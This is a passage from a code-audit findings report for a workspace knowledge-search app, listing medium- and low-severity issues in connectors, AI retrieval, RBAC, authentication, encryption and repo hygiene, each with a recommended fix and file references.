- **What is required:** A central audit helper called on every security-relevant mutation and data export, with actor, IP, user agent, target and before/after, append-only, with retention and export (S3/SIEM/webhook).
- **Required by:** enterprise goal (audit logs)
- **Fix:** Create lib/audit.ts and instrument auth, teams, roles, sources, api-keys, settings, chats export and documents delete. Capture x-forwarded-for and add an audit:read permission.
- **Files:** [`app/api/settings/password/route.ts:49-61`](../../app/api/settings/password/route.ts#L49-L61), [`prisma/schema.prisma:296-309`](../../prisma/schema.prisma#L296-L309), [`app/api/audit-logs/route.ts:16-19`](../../app/api/audit-logs/route.ts#L16-L19)

### ENT-20 · Hardcoded MCP token and developer machine paths committed in .mcp.json

**Severity:** High · **Area:** Enterprise & security · **Type:** security

- **What the code does:** .mcp.json is git-tracked and holds an OMNI_MCP_TOKEN value in plaintext in env, plus Windows paths that reveal the developer's local username and folder layout. .claude/launch.json is tracked despite .gitignore listing .claude/.
- **What is required:** No secrets in the repo, and secret scanning in CI.
- **Required by:** enterprise goal (secret hygiene)
- **Fix:** Rotate the token, remove .mcp.json from git (and from history), add it to .gitignore, and enable gitleaks or GitHub secret scanning.
- **Files:** [`.mcp.json:8`](../../.mcp.json#L8), [`.mcp.json:3-6`](../../.mcp.json#L3-L6), `.gitignore:91`

## Medium

### CON-09 · Hard caps and missing pagination truncate GitHub, Gmail, Slack and Linear data

**Severity:** Medium · **Area:** Connectors & ingestion

- **What the code does:** GitHub: one page each of 30 repos, 100 issues, 50 PRs, and no comments. Gmail: at most 100 threads per run and the same query every run. Slack: conversations.list limit 200 with no cursor, newest 500 messages per channel as one document (older history drops out of the index), no thread replies. Linear: at most 1000 issues and only the first page of comments.
- **What is required:** Complete, cursor-paginated backfill followed by incremental sync. Slack documents per thread, as the guide specifies.
- **Required by:** MISSING_CONNECTORS_IMPLEMENTATION_GUIDE.md s8.8 (threads via conversations.replies), s10.8, s11.10
- **Fix:** Use octokit.paginate with since=, Gmail history/paging with a backfill window, Slack cursor pagination plus conversations.replies with one document per thread, and Linear comment pagination.
- **Files:** [`modules/sources/connectors/github.ts:82-85`](../../modules/sources/connectors/github.ts#L82-L85), [`modules/sources/connectors/github.ts:125-131`](../../modules/sources/connectors/github.ts#L125-L131), [`modules/sources/connectors/github.ts:175-182`](../../modules/sources/connectors/github.ts#L175-L182), [`modules/sources/connectors/gmail.ts:11`](../../modules/sources/connectors/gmail.ts#L11), [`modules/sources/connectors/slack.ts:127-130`](../../modules/sources/connectors/slack.ts#L127-L130), [`modules/sources/connectors/slack.ts:159`](../../modules/sources/connectors/slack.ts#L159), [`modules/sources/connectors/slack.ts:186-187`](../../modules/sources/connectors/slack.ts#L186-L187), [`modules/sources/connectors/linear.ts:84-93`](../../modules/sources/connectors/linear.ts#L84-L93), [`modules/sources/connectors/linear.ts:123`](../../modules/sources/connectors/linear.ts#L123)

### CON-10 · Linear refresh token discarded; no token refresh outside Google

**Severity:** Medium · **Area:** Connectors & ingestion

- **What the code does:** The Linear callback keeps only access_token and never stores refresh_token/expires_in. The connector has no refresh path and does not map a 401 to a re-auth error. Linear moved OAuth apps to expiring access tokens with refresh tokens in 2025, so syncs will fail once the token expires.
- **What is required:** Store refresh tokens and expiry, refresh before sync, and surface a 'reconnect required' state on revocation.
- **Required by:** MISSING_CONNECTORS_IMPLEMENTATION_GUIDE.md s11.10 'OAuth refresh behavior must be tested'
- **Fix:** Persist refreshToken/tokenExpiry for Linear and add a shared ensureFreshToken(source) helper that each connector calls; map 401 to a persisted 'reconnect required' error.
- **Files:** [`app/api/sources/linear/callback/route.ts:55-61`](../../app/api/sources/linear/callback/route.ts#L55-L61), [`app/api/sources/linear/callback/route.ts:86-109`](../../app/api/sources/linear/callback/route.ts#L86-L109), [`modules/sources/connectors/linear.ts:110-115`](../../modules/sources/connectors/linear.ts#L110-L115)

### CON-12 · Pre-try failures (Drive re-auth, missing token) never persisted; source stuck in 'syncing'

**Severity:** Medium · **Area:** Connectors & ingestion

- **What the code does:** The sync route sets status 'syncing', then the connector throws before its try/catch (google-drive.ts:86 no refresh token; 110-117 '401 Re-Auth Required'; same pattern for missing tokens in Notion/GitHub/Gmail/Slack/Linear). The route only console.errors, so the user sees 'syncing' for 15 minutes and never sees the reconnect message. Duplicated sources are created without tokens and always hit this path.
- **What is required:** Every failure writes status=error with an actionable message.
- **Required by:** MVP_PLAN.md Feature 1 'view sync status'
- **Fix:** Wrap the whole connector body (including token setup) in the try that persists errors, or persist errors in the sync dispatcher/worker. Make duplicate copy tokens or require a reconnect.
- **Files:** [`modules/sources/connectors/google-drive.ts:84-117`](../../modules/sources/connectors/google-drive.ts#L84-L117), [`app/api/sources/[sourceId]/sync/route.ts:57-59`](../../app/api/sources/%5BsourceId%5D/sync/route.ts#L57-L59), [`app/api/sources/[sourceId]/duplicate/route.ts:42-51`](../../app/api/sources/%5BsourceId%5D/duplicate/route.ts#L42-L51)

### CON-13 · Document.updatedAt reflects index time, not source modification time, for Notion/Drive/Gmail/GitHub

**Severity:** Medium · **Area:** Connectors & ingestion

- **What the code does:** Only Slack and Linear set updatedAt from the provider. Notion (last_edited_time), Drive (modifiedTime), Gmail (last message date) and GitHub (updated_at) rely on Prisma @updatedAt, so a 3-year-old document is scored 'Fresh' when first indexed. Freshness decay also has no entries for gmail_thread, google_sheet or pdf.
- **What is required:** Freshness is computed from the source's last-modified timestamp.
- **Required by:** docs/md/CLAUDE.md temporal-freshness scoring; MISSING_CONNECTORS_IMPLEMENTATION_GUIDE.md s8.8 'Store timestamp for temporal scoring'
- **Fix:** Set updatedAt to the provider timestamp in every upsert, and add decay rates for the missing file types.
- **Files:** [`modules/sources/connectors/notion.ts:210-231`](../../modules/sources/connectors/notion.ts#L210-L231), [`modules/sources/connectors/google-drive.ts:351-372`](../../modules/sources/connectors/google-drive.ts#L351-L372), [`modules/sources/connectors/gmail.ts:169-190`](../../modules/sources/connectors/gmail.ts#L169-L190), [`modules/sources/connectors/github.ts:269-292`](../../modules/sources/connectors/github.ts#L269-L292), [`lib/freshness.ts:16-21`](../../lib/freshness.ts#L16-L21)

### CON-15 · No rate-limit/backoff for Slack, GitHub (per call), Drive or embeddings; sequential per-chunk embedding

**Severity:** Medium · **Area:** Connectors & ingestion

- **What the code does:** slackFetch throws on any non-OK response, including 429 Retry-After. GitHub checks the rate limit once at the start. Linear retries 429 by unbounded recursion. Embeddings are one HTTP call per chunk, one after another, so large tenants will hit OpenAI limits and fall into CON-07.
- **What is required:** Shared retry helper honoring Retry-After, bounded attempts, and batched embeddings.
- **Required by:** MISSING_CONNECTORS_IMPLEMENTATION_GUIDE.md s8.10 'Add retry/backoff'
- **Fix:** Extract Notion's withRetry into lib/, add Retry-After support and use it in all connectors. Batch embeddings with up to 2048 inputs per request.
- **Files:** [`modules/sources/connectors/slack.ts:19-25`](../../modules/sources/connectors/slack.ts#L19-L25), [`modules/sources/connectors/github.ts:48-61`](../../modules/sources/connectors/github.ts#L48-L61), [`modules/sources/connectors/linear.ts:35-41`](../../modules/sources/connectors/linear.ts#L35-L41), [`modules/sources/connectors/notion.ts:243-266`](../../modules/sources/connectors/notion.ts#L243-L266)

### AI-10 · Conversation state does not feed retrieval; history handling is naive

**Severity:** Medium · **Area:** AI features

- **What the code does:** Only the raw current question is embedded, so follow-ups ('what about the second option?') retrieve poorly. History is the last 6 rows filtered by msg.text !== question, which also drops earlier identical questions. Old assistant answers keep [n] citations that point at a previous turn's sources. No summarisation of long threads.
- **What is required:** Query rewriting or condensation from the history before retrieval, history filtered by message id, and citations rebased or stripped from past turns.
- **Required by:** FEATURE_2_STATEFUL_ASK.md §3 POST /api/ask (multi-turn coherent QA)
- **Fix:** Use a cheap Haiku call to turn (history + question) into a standalone search query, exclude the just-saved message by id, and strip [n] markers from history turns.
- **Files:** [`app/api/ask/route.ts:135-151`](../../app/api/ask/route.ts#L135-L151), [`app/api/ask/route.ts:187`](../../app/api/ask/route.ts#L187)

### AI-11 · Embedding fallback silently mixes incompatible vector spaces; missing-key failure modes are opaque

**Severity:** Medium · **Area:** AI features

- **What the code does:** On 403, 404 or any message containing 'not found', generateEmbedding falls back to text-embedding-ada-002. Its 1536-dimension vectors are in a different space from the stored text-embedding-3-small vectors, so similarity scores become meaningless without any error. With OPENAI_API_KEY unset the client uses 'dummy-key-for-build', and /api/ask then returns HTTP 500 carrying the raw provider error text. The Anthropic client is created without a key check, so a missing ANTHROPIC_API_KEY only shows up mid-stream as a generic error, after the user message has been saved. There is no startup or config health check.
- **What is required:** One embedding model, recorded per chunk, with a hard failure on mismatch, plus clear admin-facing configuration errors and no internal error text sent to clients.
- **Required by:** enterprise goal (reliability)
- **Fix:** Remove the ada-002 fallback, or store embedding_model on chunks and filter on it. Validate keys at boot or in a /api/health endpoint, and return sanitised errors.
- **Files:** [`lib/embeddings.ts:8-10`](../../lib/embeddings.ts#L8-L10), [`lib/embeddings.ts:27-53`](../../lib/embeddings.ts#L27-L53), [`lib/anthropic.ts:6`](../../lib/anthropic.ts#L6), [`app/api/ask/route.ts:129-133`](../../app/api/ask/route.ts#L129-L133), [`app/api/ask/route.ts:427-435`](../../app/api/ask/route.ts#L427-L435), [`app/api/ask/route.ts:451-461`](../../app/api/ask/route.ts#L451-L461), [`lib/embeddings.ts:20-47`](../../lib/embeddings.ts#L20-L47), [`scripts/init-pgvector.ts:27`](../../scripts/init-pgvector.ts#L27), [`app/api/ask/route.ts:187`](../../app/api/ask/route.ts#L187)
- **Also reported as:** CON-14 (merged)

### AI-12 · Citations are chunk-level, duplicated per document, unverified, and lack snippets/ids

**Severity:** Medium · **Area:** AI features

- **What the code does:** Each of the up to 8 chunks becomes its own numbered source, so one document can appear as [1], [3] and [5]. Saved sources carry title, url, type and freshness only: no documentId, chunkId or quoted snippet. The model's [n] markers are never checked against the source count. Slack citations link to the channel (slack://channel) rather than the message.
- **What is required:** Document-level sources with deduped numbering, a supporting snippet per citation, stable ids for click-through and audit, and validation that strips invalid markers.
- **Required by:** MVP_PLAN Feature 2 'source attribution'; enterprise goal (ask with citations)
- **Fix:** Group chunks by document_id before numbering, include document_id, chunk_id and an excerpt in sources, and post-validate citation indices. Consider the Claude citations feature (search_result or document blocks) so the API returns verified spans.
- **Files:** [`app/api/ask/route.ts:277-306`](../../app/api/ask/route.ts#L277-L306), [`app/api/ask/route.ts:396-405`](../../app/api/ask/route.ts#L396-L405), [`modules/sources/connectors/slack.ts:186-188`](../../modules/sources/connectors/slack.ts#L186-L188)

### AI-13 · Freshness is document-level; Slack channels are one document so old messages score 'Fresh'

**Severity:** Medium · **Area:** AI features

- **What the code does:** Freshness uses documents.updated_at. The Slack connector indexes a whole channel as one document, with updatedAt set to the newest message, so a decision made months ago in an active channel is labelled Fresh. Chunks carry no per-message timestamp for scoring.
- **What is required:** Freshness from the timestamp of the cited content (message, comment or revision), with chunk-level dates.
- **Required by:** docs/md/CLAUDE.md /api/ask step 5 (temporal confidence)
- **Fix:** Store an occurred_at value (first or last message time) in chunk metadata, chunk Slack by thread or day, and score freshness from chunk metadata.
- **Files:** [`lib/freshness.ts:13`](../../lib/freshness.ts#L13), [`app/api/ask/route.ts:199`](../../app/api/ask/route.ts#L199), [`app/api/ask/route.ts:281-285`](../../app/api/ask/route.ts#L281-L285), [`modules/sources/connectors/slack.ts:185-217`](../../modules/sources/connectors/slack.ts#L185-L217)

### AI-15 · Project matching/refresh is regex full-scan on every sync; 'ai' matching and project summary unimplemented

**Severity:** Medium · **Area:** AI features

- **What the code does:** refreshWorkspaceProjects runs after every manual sync and, for each project, runs case-insensitive regex scans over documents.raw_content for the whole workspace. Nothing indexes this, so cost grows with projects times documents. Semantic or 'ai' matching is reserved but never implemented. Project.summary and summaryAt exist but nothing writes them. Memory extraction caps each document at 12k characters, so long documents are only partly read.
- **What is required:** Incremental matching of only changed documents, semantic project classification for documents that don't mention the name, and an LLM-generated project status summary.
- **Required by:** enterprise goal (organize work by project)
- **Fix:** Match only documents changed in the sync batch, add embedding-similarity suggestions (status 'suggested', method 'ai'), and generate Project.summary from memories in the scheduled job.
- **Files:** [`lib/project-matching.ts:11`](../../lib/project-matching.ts#L11), [`lib/project-matching.ts:104-116`](../../lib/project-matching.ts#L104-L116), [`lib/project-matching.ts:177-189`](../../lib/project-matching.ts#L177-L189), [`prisma/schema.prisma:356-357`](../../prisma/schema.prisma#L356-L357), [`lib/project-memory.ts:20`](../../lib/project-memory.ts#L20)

### ENT-12 · Viewer-role users can connect, upload and create documents (missing sources:write checks)

**Severity:** Medium · **Area:** Enterprise & security · **Type:** rbac

- **What the code does:** All six /api/sources/*/connect routes, /api/sources/upload and POST /api/documents call auth() only. Other source mutations correctly require SOURCES_WRITE.
- **What is required:** Consistent requirePermission(SOURCES_WRITE) on every ingestion path.
- **Required by:** lib/rbac.ts DefaultRoles
- **Fix:** Swap to requirePermission(Permissions.SOURCES_WRITE). Add a route-level test that enumerates handlers and asserts a permission check.
- **Files:** [`app/api/sources/slack/connect/route.ts:8`](../../app/api/sources/slack/connect/route.ts#L8), [`app/api/sources/google-drive/connect/route.ts:17`](../../app/api/sources/google-drive/connect/route.ts#L17), [`app/api/sources/notion/connect/route.ts:8`](../../app/api/sources/notion/connect/route.ts#L8), [`app/api/sources/github/connect/route.ts:8`](../../app/api/sources/github/connect/route.ts#L8), [`app/api/sources/gmail/connect/route.ts:15`](../../app/api/sources/gmail/connect/route.ts#L15), [`app/api/sources/linear/connect/route.ts:8`](../../app/api/sources/linear/connect/route.ts#L8), [`app/api/sources/upload/route.ts:10`](../../app/api/sources/upload/route.ts#L10), [`app/api/documents/route.ts:53`](../../app/api/documents/route.ts#L53)

### ENT-13 · Invite can attach the new user to teams in other workspaces (IDOR) and injects unescaped HTML into email

**Severity:** Medium · **Area:** Enterprise & security · **Type:** tenancy

- **What the code does:** teamIds from the request body are connected without checking team.workspaceId, so an admin of workspace A who knows a team UUID in B can add their user to B's team, and that user then appears in B's team listings. The invite email interpolates 'name' into HTML without escaping. Temporary passwords are emailed in plaintext and returned in API responses outside production or when email fails.
- **What is required:** Validate every teamId against the caller's workspace, use signed invite links with an accept flow, and HTML-escape user input.
- **Required by:** enterprise goal (tenant isolation)
- **Fix:** Use prisma.team.findMany({where:{id:{in:teamIds},workspaceId}}) and reject on count mismatch. Replace temp passwords with a one-time invite token and escape the template.
- **Files:** [`app/api/teams/members/route.ts:16`](../../app/api/teams/members/route.ts#L16), [`app/api/teams/members/route.ts:56-69`](../../app/api/teams/members/route.ts#L56-L69), [`app/api/teams/members/route.ts:73-85`](../../app/api/teams/members/route.ts#L73-L85), [`app/api/teams/members/route.ts:116`](../../app/api/teams/members/route.ts#L116)

### ENT-14 · Weak, partial rate limiting and brute-force protection

**Severity:** Medium · **Area:** Enterprise & security · **Type:** security

- **What the code does:** Only /api/ask uses lib/rate-limit. Login uses a per-process Map keyed by email: no IP dimension, reset on restart, not shared across instances, unbounded growth. register, forgot-password (email bombing, token churn), reset-password, search, upload and the OAuth routes have no limits. The rate-limit memory fallback is also an unbounded Map.
- **What is required:** A Redis-backed limiter per IP and per account on all auth endpoints, plus per-workspace API quotas.
- **Required by:** enterprise goal (rate limiting)
- **Fix:** Use lib/rate-limit (Redis) in a middleware.ts keyed by IP and route, add account lockout with backoff, and add a CAPTCHA on signup and forgot-password.
- **Files:** [`lib/rate-limit.ts:18`](../../lib/rate-limit.ts#L18), [`lib/rate-limit.ts:44-58`](../../lib/rate-limit.ts#L44-L58), [`app/api/ask/route.ts:77`](../../app/api/ask/route.ts#L77), [`app/api/auth/login/route.ts:14-56`](../../app/api/auth/login/route.ts#L14-L56), [`app/api/auth/register/route.ts:17-35`](../../app/api/auth/register/route.ts#L17-L35), [`app/api/auth/forgot-password/route.ts:6-46`](../../app/api/auth/forgot-password/route.ts#L6-L46)

### ENT-15 · Password reset: plaintext token storage, enumeration via error path, no session invalidation

**Severity:** Medium · **Area:** Enterprise & security · **Type:** auth

- **What the code does:** resetToken is stored raw and looked up by equality. When email sending fails the route returns 500 only for existing accounts, which leaks whether the account exists. Reset does not revoke sessions. The base URL falls back to a hardcoded vercel.app domain. The password policy is length 8 only.
- **What is required:** Hashed tokens, a uniform response, session revocation, and a configurable password policy.
- **Required by:** enterprise goal (auth)
- **Fix:** Store sha256(token), always return 200, bump sessionVersion on reset, require NEXT_PUBLIC_APP_URL in production, and add a password policy setting.
- **Files:** [`app/api/auth/forgot-password/route.ts:29-35`](../../app/api/auth/forgot-password/route.ts#L29-L35), [`app/api/auth/forgot-password/route.ts:38`](../../app/api/auth/forgot-password/route.ts#L38), [`app/api/auth/forgot-password/route.ts:44-46`](../../app/api/auth/forgot-password/route.ts#L44-L46), [`app/api/auth/reset-password/route.ts:18-25`](../../app/api/auth/reset-password/route.ts#L18-L25), [`app/api/auth/reset-password/route.ts:13-15`](../../app/api/auth/reset-password/route.ts#L13-L15)

### ENT-16 · Token encryption uses crypto-js passphrase AES-CBC (no AEAD, MD5 KDF, no rotation/KMS)

**Severity:** Medium · **Area:** Enterprise & security · **Type:** security

- **What the code does:** CryptoJS.AES.encrypt(text, passphrase) derives the key with OpenSSL EVP_BytesToKey (MD5, 1 iteration) and uses unauthenticated CBC. There is a single global key with no key ID, so rotation would break every stored token. Document rawContent and chunks are stored in plaintext.
- **What is required:** AES-256-GCM via node:crypto with a 32-byte key from KMS, a versioned key ID prefix, envelope encryption, a per-tenant key option (BYOK), and rotation tooling.
- **Required by:** enterprise goal (encryption of tokens at rest)
- **Fix:** Write lib/crypto v2 with GCM and a 'v2:<kid>:' prefix and lazily re-encrypt on read. Integrate AWS KMS or GCP KMS.
- **Files:** [`lib/crypto.ts:1-16`](../../lib/crypto.ts#L1-L16), [`prisma/schema.prisma:86-87`](../../prisma/schema.prisma#L86-L87), [`prisma/schema.prisma:110`](../../prisma/schema.prisma#L110)

### ENT-23 · No security headers or middleware (CSP, HSTS, frame-ancestors) and no central auth gate

**Severity:** Medium · **Area:** Enterprise & security · **Type:** security

- **What the code does:** next.config.ts is empty and there is no middleware.ts anywhere. Every route must remember to call auth(), and no CSP, HSTS, X-Frame-Options or Referrer-Policy is set, which matters given that state JWTs travel in URLs (ENT-01). Origin is derived from x-forwarded-host when NEXT_PUBLIC_APP_URL is unset.
- **What is required:** Security headers via next.config headers(), a middleware that rejects unauthenticated /api and /dashboard requests by default, and origin pinned by config.
- **Required by:** enterprise goal (security)
- **Fix:** Add middleware.ts with an allowlist of public routes plus headers, and require NEXT_PUBLIC_APP_URL in production.
- **Files:** `next.config.ts:1-7`, [`app/api/sources/notion/connect/route.ts:12-13`](../../app/api/sources/notion/connect/route.ts#L12-L13), [`app/api/sources/github/connect/route.ts:13`](../../app/api/sources/github/connect/route.ts#L13), [`app/api/sources/notion/callback/route.ts:34-35`](../../app/api/sources/notion/callback/route.ts#L34-L35)

### ENT-27 · RBAC model gaps: legacy role string bypass, auto-heal privilege write, coarse permissions

**Severity:** Medium · **Area:** Enterprise & security · **Type:** rbac

- **What the code does:** Checks mix User.role=='admin' (audit-logs, settings, source-access, ask, search) with permission arrays. auth() silently writes the Admin roleId for legacy admins on any request. There are no permissions for settings, audit, API keys, billing or members-admin. teams:manage doubles as 'workspace admin'. Roles are not scoped to teams or projects, and GET /api/teams/roles auto-seeds roles on read.
- **What is required:** A single permission source of truth with explicit admin permissions (settings:manage, members:manage, audit:read, apikeys:manage, billing:manage) and optional resource-scoped roles.
- **Required by:** lib/rbac.ts
- **Fix:** Migrate legacy role into roleId once, drop user.role checks, extend Permissions, and seed via migration, not on read.
- **Files:** [`lib/auth-server.ts:93-106`](../../lib/auth-server.ts#L93-L106), [`app/api/audit-logs/route.ts:17`](../../app/api/audit-logs/route.ts#L17), [`app/api/settings/route.ts:73`](../../app/api/settings/route.ts#L73), [`lib/source-access.ts:19`](../../lib/source-access.ts#L19), [`lib/rbac.ts:123-134`](../../lib/rbac.ts#L123-L134), [`app/api/teams/roles/route.ts:15-22`](../../app/api/teams/roles/route.ts#L15-L22)

## Low

### CON-18 · Notion database-row sync uses the legacy databases/{id}/query endpoint with @notionhq/client 5.x

**Severity:** Low · **Area:** Connectors & ingestion

- **What the code does:** The lockfile pins @notionhq/client 5.22.0, whose default Notion-Version uses data sources: search returns data_source objects, and databases/{id}/query is superseded by data_sources/{id}/query. The isFullDatabase filter and legacy path may silently index zero DB rows (rows that also appear in page search are still picked up).
- **What is required:** DB rows synced through the current data-sources API.
- **Required by:** NOTION_CONNECTOR.md (database rows)
- **Fix:** Verify against a real workspace. Switch to the dataSources.query API, or pin the notionVersion explicitly.
- **Files:** [`modules/sources/connectors/notion.ts:84-109`](../../modules/sources/connectors/notion.ts#L84-L109), [`package-lock.json:2524-2525`](../../package-lock.json#L2524-L2525)

### AI-16 · Analytics/usage metrics are mislabeled and inefficient

**Severity:** Low · **Area:** AI features

- **What the code does:** 'queries' counts chat sessions, not questions. 'activeUsers' counts all users. storageUsedMb loads raw_content for every document into memory. No 'Time Saved' figure, no answer-quality metric (thumbs-up rate) and no p95 latency, although success metrics call for them.
- **What is required:** Questions counted from user ChatMessages, active users counted from activity in a time window, storage computed with SQL (SUM(octet_length)), and quality and latency metrics.
- **Required by:** MVP_PLAN Feature 5 KPI cards (Queries This Week, Time Saved)
- **Fix:** Count chatMessage rows with sender 'user', derive active users from recent messages, compute storage with an SQL aggregate, and add thumbs-up rate and latency from stored usage records (AI-08).
- **Files:** [`app/api/analytics/route.ts:11-41`](../../app/api/analytics/route.ts#L11-L41), [`app/api/usage/route.ts:22-28`](../../app/api/usage/route.ts#L22-L28)

### AI-17 · Chunker is word-count based and structure-unaware

**Severity:** Low · **Area:** AI features

- **What the code does:** Fixed 400-word windows with a 50-word overlap, ignoring headings, threads, code and tables. tokenCount stores the word count. Chunks get a '[title]' prefix only.
- **What is required:** Structure-aware chunking (by heading, thread or issue comment), with real token counts and per-chunk metadata (author, timestamp, permalink).
- **Required by:** MVP_PLAN Feature 1 'Fetch → Parse → Chunk → Embed'
- **Fix:** Add per-source chunk strategies (Slack threads, markdown headings, issue plus comments), count tokens with a tokenizer, and carry per-chunk metadata into citations.
- **Files:** [`modules/ai/chunker.ts:12-13`](../../modules/ai/chunker.ts#L12-L13), [`modules/ai/chunker.ts:19-52`](../../modules/ai/chunker.ts#L19-L52)

### ENT-28 · Notifications: shared read-state for broadcasts, raw error messages, no external channels

**Severity:** Low · **Area:** Enterprise & security · **Type:** quality

- **What the code does:** Broadcast notifications (userId null) have one isRead flag, so the first reader marks them read for everyone. The per-id read route updates broadcast rows the same way. Unauthorized errors come back as 500 with error.message. There is no email, Slack or webhook delivery and no user preferences.
- **What is required:** Per-user receipt table, proper 401s, and channel preferences.
- **Required by:** enterprise goal (notifications)
- **Fix:** Add a NotificationReceipt(userId, notificationId, readAt) and map the Unauthorized error to 401.
- **Files:** [`app/api/notifications/route.ts:35-45`](../../app/api/notifications/route.ts#L35-L45), [`app/api/notifications/route.ts:23-26`](../../app/api/notifications/route.ts#L23-L26), [`app/api/notifications/[id]/read/route.ts:14-21`](../../app/api/notifications/%5Bid%5D/read/route.ts#L14-L21), [`prisma/schema.prisma:412-427`](../../prisma/schema.prisma#L412-L427)

### ENT-29 · Transactional email via Gmail SMTP account

**Severity:** Low · **Area:** Enterprise & security · **Type:** infra

- **What the code does:** nodemailer service 'gmail' with EMAIL_USER/EMAIL_PASS. This is subject to Gmail sending limits, has no custom-domain DKIM, and sends from a personal-style address. Reset and invite links fall back to a hardcoded preview domain.
- **What is required:** SES, SendGrid or Postmark on a verified domain, with templates and bounce handling.
- **Required by:** enterprise goal (notifications/infra)
- **Fix:** Swap the transport behind lib/email.ts and require the APP_URL config.
- **Files:** [`lib/email.ts:13-22`](../../lib/email.ts#L13-L22), [`app/api/teams/members/route.ts:72`](../../app/api/teams/members/route.ts#L72), [`app/api/auth/forgot-password/route.ts:38`](../../app/api/auth/forgot-password/route.ts#L38)

### ENT-30 · Repo hygiene: boilerplate README, stale failed build log, one-off codemod scripts, personal documents committed

**Severity:** Low · **Area:** Enterprise & security · **Type:** docs

- **What the code does:** README.md is unchanged create-next-app boilerplate. build_output.txt is a UTF-16 log of a failed Windows build (syntax error in SourcesMain.tsx) that exposes local paths. scripts/fix-*.js are seven one-shot regex codemods that rewrite catch blocks, unused params and imports across the tree to silence build and lint errors. They are not part of any build and are risky to re-run. docs/reports/ tracks personal documents (internship certificates, weekly reports) unrelated to the product.
- **What is required:** A README covering architecture, setup, env, security model and deployment. No build artifacts, throwaway scripts or personal documents in the repo.
- **Required by:** enterprise goal (quality/docs)
- **Fix:** Rewrite the README, delete build_output.txt and scripts/fix-*.js, and move personal documents out of the repo (and its history).
- **Files:** [`README.md:1-36`](../../README.md#L1-L36), [`build_output.txt:1`](../../build_output.txt#L1), [`scripts/fix-all-catches.js:1-10`](../../scripts/fix-all-catches.js#L1-L10), [`scripts/fix-build-final.js:1-9`](../../scripts/fix-build-final.js#L1-L9), `docs/reports/`
